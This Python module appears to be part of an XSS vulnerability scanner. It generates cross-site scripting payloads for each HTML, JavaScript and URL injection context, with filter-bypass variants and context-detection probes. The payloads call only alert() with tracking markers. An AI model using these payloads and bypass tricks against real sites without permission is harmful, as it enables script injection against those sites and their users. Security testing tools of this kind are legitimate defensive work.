"""
PayloadGenerator - Context-aware XSS payload generation.

This module provides dynamic payload generation based on the injection context,
adapting payloads to be effective in different HTML/JS positions.
"""

from enum import Enum, auto
from dataclasses import dataclass
from typing import List, Optional
import random
import string


class InjectionContext(Enum):
    """
    Enumeration of supported injection contexts.

    Each context represents a different position in HTML/JS where user input
    might be reflected, requiring different payload strategies.
    """
    # HTML Contexts
    TEXT_NODE = auto()          # Inside text content: <div>USER_INPUT</div>
    ATTRIBUTE_VALUE = auto()    # Inside attribute value: <input value="USER_INPUT">
    ATTRIBUTE_NAME = auto()     # As attribute name: <div USER_INPUT="value">
    TAG_NAME = auto()           # Inside tag name: <USER_INPUT>content</USER_INPUT>
    COMMENT = auto()            # Inside HTML comment: <!-- USER_INPUT -->

    # JavaScript Contexts
    JS_STRING = auto()          # Inside JS string: var x = "USER_INPUT";
    JS_TEMPLATE = auto()        # Inside template literal: `${USER_INPUT}`
    JS_CODE = auto()            # Direct JS code context

    # URL Contexts
    URL_PARAMETER = auto()      # Inside URL: href="http://example.com?q=USER_INPUT"

    # Special Contexts
    UNKNOWN = auto()            # Unknown/generic context


@dataclass
class Payload:
    """Represents an XSS payload with metadata."""
    value: str
    context: InjectionContext
    description: str
    bypass_technique: Optional[str] = None

    def __str__(self) -> str:
        return self.value


class PayloadGenerator:
    """
    Generates context-aware XSS payloads.

    This class dynamically adapts payloads based on the injection position,
    ensuring that generated payloads are appropriate for the specific context
    where user input is reflected.

    Payload Selection Strategy:
    --------------------------
    1. TEXT_NODE: Inject complete HTML tags with event handlers
    2. ATTRIBUTE_VALUE: Break out of attribute, inject new attributes/tags
    3. ATTRIBUTE_NAME: Inject event handlers as new attributes
    4. TAG_NAME: Attempt to create valid tags with handlers
    5. JS_STRING: Break out of string context, inject JS code
    6. JS_TEMPLATE: Exploit template literal interpolation
    7. COMMENT: Break out of comment context
    8. URL_PARAMETER: Use javascript: protocol or event handlers
    """

    # Unique marker for tracking reflections
    REFLECTION_MARKER = "XSS_PROBE_"

    def __init__(self, include_bypass_techniques: bool = True):
        """
        Initialize the PayloadGenerator.

        Args:
            include_bypass_techniques: Whether to include filter bypass payloads
        """
        self.include_bypass_techniques = include_bypass_techniques
        self._payload_counter = 0

    def _generate_marker(self) -> str:
        """Generate a unique marker for tracking reflections."""
        self._payload_counter += 1
        random_suffix = ''.join(random.choices(string.ascii_lowercase, k=6))
        return f"{self.REFLECTION_MARKER}{self._payload_counter}_{random_suffix}"

    def get_payloads(self, context: InjectionContext) -> List[Payload]:
        """
        Get payloads appropriate for the specified injection context.

        Args:
            context: The injection context to generate payloads for

        Returns:
            List of Payload objects tailored to the context
        """
        payload_methods = {
            InjectionContext.TEXT_NODE: self._text_node_payloads,
            InjectionContext.ATTRIBUTE_VALUE: self._attribute_value_payloads,
            InjectionContext.ATTRIBUTE_NAME: self._attribute_name_payloads,
            InjectionContext.TAG_NAME: self._tag_name_payloads,
            InjectionContext.COMMENT: self._comment_payloads,
            InjectionContext.JS_STRING: self._js_string_payloads,
            InjectionContext.JS_TEMPLATE: self._js_template_payloads,
            InjectionContext.JS_CODE: self._js_code_payloads,
            InjectionContext.URL_PARAMETER: self._url_parameter_payloads,
            InjectionContext.UNKNOWN: self._generic_payloads,
        }

        method = payload_methods.get(context, self._generic_payloads)
        return method()

    def get_all_payloads(self) -> List[Payload]:
        """Get payloads for all contexts (comprehensive scan)."""
        all_payloads = []
        for context in InjectionContext:
            all_payloads.extend(self.get_payloads(context))
        return all_payloads

    def _text_node_payloads(self) -> List[Payload]:
        """
        Payloads for TEXT_NODE context.

        Strategy: Inject complete HTML tags with event handlers.
        The input is rendered as text content, so we need to create new elements.
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'<script>alert("{marker}")</script>',
                context=InjectionContext.TEXT_NODE,
                description="Basic script tag injection"
            ),
            Payload(
                value=f'<img src=x onerror="alert(\'{marker}\')">',
                context=InjectionContext.TEXT_NODE,
                description="Image tag with onerror handler"
            ),
            Payload(
                value=f'<svg onload="alert(\'{marker}\')">',
                context=InjectionContext.TEXT_NODE,
                description="SVG with onload handler"
            ),
            Payload(
                value=f'<body onload="alert(\'{marker}\')">',
                context=InjectionContext.TEXT_NODE,
                description="Body tag with onload"
            ),
            Payload(
                value=f'<iframe src="javascript:alert(\'{marker}\')">',
                context=InjectionContext.TEXT_NODE,
                description="Iframe with javascript protocol"
            ),
            Payload(
                value=f'<details open ontoggle="alert(\'{marker}\')">',
                context=InjectionContext.TEXT_NODE,
                description="Details element with ontoggle"
            ),
        ]

        if self.include_bypass_techniques:
            payloads.extend([
                Payload(
                    value=f'<ScRiPt>alert("{marker}")</sCrIpT>',
                    context=InjectionContext.TEXT_NODE,
                    description="Mixed case script tag",
                    bypass_technique="case_variation"
                ),
                Payload(
                    value=f'<img src=x onerror=alert("{marker}")>',
                    context=InjectionContext.TEXT_NODE,
                    description="No quotes in attribute",
                    bypass_technique="quote_removal"
                ),
                Payload(
                    value=f'<svg/onload=alert("{marker}")>',
                    context=InjectionContext.TEXT_NODE,
                    description="No space before attribute",
                    bypass_technique="space_removal"
                ),
            ])

        return payloads

    def _attribute_value_payloads(self) -> List[Payload]:
        """
        Payloads for ATTRIBUTE_VALUE context.

        Strategy: Break out of the attribute value and inject new attributes
        or close the tag and start a new one.
        Example: <input value="USER_INPUT"> -> <input value=""><script>...
        """
        marker = self._generate_marker()
        payloads = [
            # Double quote breakout
            Payload(
                value=f'"><script>alert("{marker}")</script>',
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Break out with double quote, inject script"
            ),
            Payload(
                value=f'" onmouseover="alert(\'{marker}\')" x="',
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Inject onmouseover handler"
            ),
            Payload(
                value=f'" onfocus="alert(\'{marker}\')" autofocus="',
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Inject onfocus with autofocus"
            ),
            # Single quote breakout
            Payload(
                value=f"'><script>alert('{marker}')</script>",
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Break out with single quote, inject script"
            ),
            Payload(
                value=f"' onmouseover='alert(\"{marker}\")' x='",
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Single quote breakout with handler"
            ),
            # Event handler injection
            Payload(
                value=f'"><img src=x onerror="alert(\'{marker}\')">',
                context=InjectionContext.ATTRIBUTE_VALUE,
                description="Close tag, inject img with error handler"
            ),
        ]

        if self.include_bypass_techniques:
            payloads.extend([
                Payload(
                    value=f'"	onmouseover="alert(\'{marker}\')"	x="',
                    context=InjectionContext.ATTRIBUTE_VALUE,
                    description="Tab character instead of space",
                    bypass_technique="whitespace_variation"
                ),
                Payload(
                    value=f'"/onmouseover="alert(\'{marker}\')"/x="',
                    context=InjectionContext.ATTRIBUTE_VALUE,
                    description="Slash as attribute separator",
                    bypass_technique="separator_variation"
                ),
            ])

        return payloads

    def _attribute_name_payloads(self) -> List[Payload]:
        """
        Payloads for ATTRIBUTE_NAME context.

        Strategy: Inject event handler attributes directly since input is used
        as an attribute name. We can inject complete attributes with handlers.
        Example: <div USER_INPUT="value"> -> <div onmouseover=alert(1) ="value">
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'onmouseover=alert("{marker}")',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Direct onmouseover injection"
            ),
            Payload(
                value=f'onclick=alert("{marker}")',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Direct onclick injection"
            ),
            Payload(
                value=f'onfocus=alert("{marker}") autofocus',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Onfocus with autofocus trigger"
            ),
            Payload(
                value=f'onload=alert("{marker}")',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Direct onload injection"
            ),
            Payload(
                value=f'onerror=alert("{marker}") src=x',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Onerror with invalid src"
            ),
            Payload(
                value=f'onmouseenter=alert("{marker}")',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Onmouseenter handler"
            ),
            # Close current tag, start new one
            Payload(
                value=f'><img src=x onerror=alert("{marker}")>',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Close tag and inject new element"
            ),
            Payload(
                value=f'><script>alert("{marker}")</script>',
                context=InjectionContext.ATTRIBUTE_NAME,
                description="Close tag and inject script"
            ),
        ]

        if self.include_bypass_techniques:
            payloads.extend([
                Payload(
                    value=f'OnMoUsEoVeR=alert("{marker}")',
                    context=InjectionContext.ATTRIBUTE_NAME,
                    description="Mixed case event handler",
                    bypass_technique="case_variation"
                ),
                Payload(
                    value=f'onmouseover\t=\talert("{marker}")',
                    context=InjectionContext.ATTRIBUTE_NAME,
                    description="Tab characters around equals",
                    bypass_technique="whitespace_variation"
                ),
            ])

        return payloads

    def _tag_name_payloads(self) -> List[Payload]:
        """
        Payloads for TAG_NAME context.

        Strategy: Create valid tag names or break out of tag context.
        Example: <USER_INPUT> -> <script> or <img src=x onerror=...>
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'script>alert("{marker}")</script',
                context=InjectionContext.TAG_NAME,
                description="Complete script tag"
            ),
            Payload(
                value=f'img src=x onerror=alert("{marker}")',
                context=InjectionContext.TAG_NAME,
                description="Image tag with handler"
            ),
            Payload(
                value=f'svg onload=alert("{marker}")',
                context=InjectionContext.TAG_NAME,
                description="SVG with onload"
            ),
            Payload(
                value=f'body onload=alert("{marker}")',
                context=InjectionContext.TAG_NAME,
                description="Body with onload"
            ),
            Payload(
                value=f'iframe src="javascript:alert(\'{marker}\')"',
                context=InjectionContext.TAG_NAME,
                description="Iframe with javascript URL"
            ),
        ]

        return payloads

    def _comment_payloads(self) -> List[Payload]:
        """
        Payloads for COMMENT context.

        Strategy: Break out of the HTML comment context.
        Example: <!-- USER_INPUT --> -> <!-- --><script>...
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'--><script>alert("{marker}")</script><!--',
                context=InjectionContext.COMMENT,
                description="Break out of comment, inject script"
            ),
            Payload(
                value=f'--><img src=x onerror="alert(\'{marker}\')"><!--',
                context=InjectionContext.COMMENT,
                description="Break out, inject img handler"
            ),
            Payload(
                value=f'--><svg onload="alert(\'{marker}\')"><!--',
                context=InjectionContext.COMMENT,
                description="Break out, inject SVG"
            ),
        ]

        return payloads

    def _js_string_payloads(self) -> List[Payload]:
        """
        Payloads for JS_STRING context.

        Strategy: Break out of JavaScript string and inject code.
        Example: var x = "USER_INPUT"; -> var x = "";alert(1);//
        """
        marker = self._generate_marker()
        payloads = [
            # Double quote string breakout
            Payload(
                value=f'";alert("{marker}");//',
                context=InjectionContext.JS_STRING,
                description="Break double quote string, inject alert"
            ),
            Payload(
                value=f'"+alert("{marker}")+"',
                context=InjectionContext.JS_STRING,
                description="Concatenation breakout"
            ),
            # Single quote string breakout
            Payload(
                value=f"';alert('{marker}');//",
                context=InjectionContext.JS_STRING,
                description="Break single quote string, inject alert"
            ),
            Payload(
                value=f"'+alert('{marker}')+'",
                context=InjectionContext.JS_STRING,
                description="Single quote concatenation breakout"
            ),
            # Close script and inject new one
            Payload(
                value=f'</script><script>alert("{marker}")</script>',
                context=InjectionContext.JS_STRING,
                description="Close script tag, inject new script"
            ),
        ]

        if self.include_bypass_techniques:
            payloads.extend([
                Payload(
                    value=f'\\";alert("{marker}");//',
                    context=InjectionContext.JS_STRING,
                    description="Escaped quote breakout",
                    bypass_technique="escape_bypass"
                ),
            ])

        return payloads

    def _js_template_payloads(self) -> List[Payload]:
        """
        Payloads for JS_TEMPLATE context.

        Strategy: Exploit template literal interpolation.
        Example: `Hello ${USER_INPUT}` -> `Hello ${alert(1)}`
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'${{alert("{marker}")}}',
                context=InjectionContext.JS_TEMPLATE,
                description="Template literal interpolation"
            ),
            Payload(
                value=f'`+alert("{marker}");//',
                context=InjectionContext.JS_TEMPLATE,
                description="Break out of template literal"
            ),
            Payload(
                value=f'}};alert("{marker}");//',
                context=InjectionContext.JS_TEMPLATE,
                description="Break interpolation context"
            ),
        ]

        return payloads

    def _js_code_payloads(self) -> List[Payload]:
        """
        Payloads for direct JS_CODE context.

        Strategy: Direct JavaScript injection.
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'alert("{marker}")',
                context=InjectionContext.JS_CODE,
                description="Direct alert call"
            ),
            Payload(
                value=f';alert("{marker}");',
                context=InjectionContext.JS_CODE,
                description="Statement breakout with alert"
            ),
            Payload(
                value=f'}}alert("{marker}"){{',
                context=InjectionContext.JS_CODE,
                description="Block breakout"
            ),
        ]

        return payloads

    def _url_parameter_payloads(self) -> List[Payload]:
        """
        Payloads for URL_PARAMETER context.

        Strategy: Use javascript: protocol or break out of URL context.
        Example: href="http://x.com?q=USER_INPUT" -> javascript:alert(1)
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'javascript:alert("{marker}")',
                context=InjectionContext.URL_PARAMETER,
                description="JavaScript protocol"
            ),
            Payload(
                value=f'" onclick="alert(\'{marker}\')" x="',
                context=InjectionContext.URL_PARAMETER,
                description="Break URL, inject handler"
            ),
            Payload(
                value=f"' onclick='alert(\"{marker}\")' x='",
                context=InjectionContext.URL_PARAMETER,
                description="Single quote URL breakout"
            ),
        ]

        return payloads

    def _generic_payloads(self) -> List[Payload]:
        """
        Generic payloads for UNKNOWN context.

        Strategy: Include a mix of payloads that work in multiple contexts.
        """
        marker = self._generate_marker()
        payloads = [
            Payload(
                value=f'<script>alert("{marker}")</script>',
                context=InjectionContext.UNKNOWN,
                description="Generic script injection"
            ),
            Payload(
                value=f'"><script>alert("{marker}")</script>',
                context=InjectionContext.UNKNOWN,
                description="Quote breakout + script"
            ),
            Payload(
                value=f"'><script>alert('{marker}')</script>",
                context=InjectionContext.UNKNOWN,
                description="Single quote breakout + script"
            ),
            Payload(
                value=f'<img src=x onerror="alert(\'{marker}\')">',
                context=InjectionContext.UNKNOWN,
                description="Image error handler"
            ),
            Payload(
                value=f'onmouseover=alert("{marker}")',
                context=InjectionContext.UNKNOWN,
                description="Event handler attribute"
            ),
        ]

        return payloads

    def get_probe_payloads(self) -> List[str]:
        """
        Get simple probe payloads for context detection.

        These payloads contain unique markers that help identify
        where and how input is reflected without triggering XSS.
        """
        return [
            'PROBE_DQ"PROBE_DQ',      # Double quote test
            "PROBE_SQ'PROBE_SQ",      # Single quote test
            "PROBE_LT<PROBE_LT",      # Less than test
            "PROBE_GT>PROBE_GT",      # Greater than test
            "PROBE_AMP&PROBE_AMP",    # Ampersand test
            "PROBE_TICK`PROBE_TICK",  # Backtick test
        ]
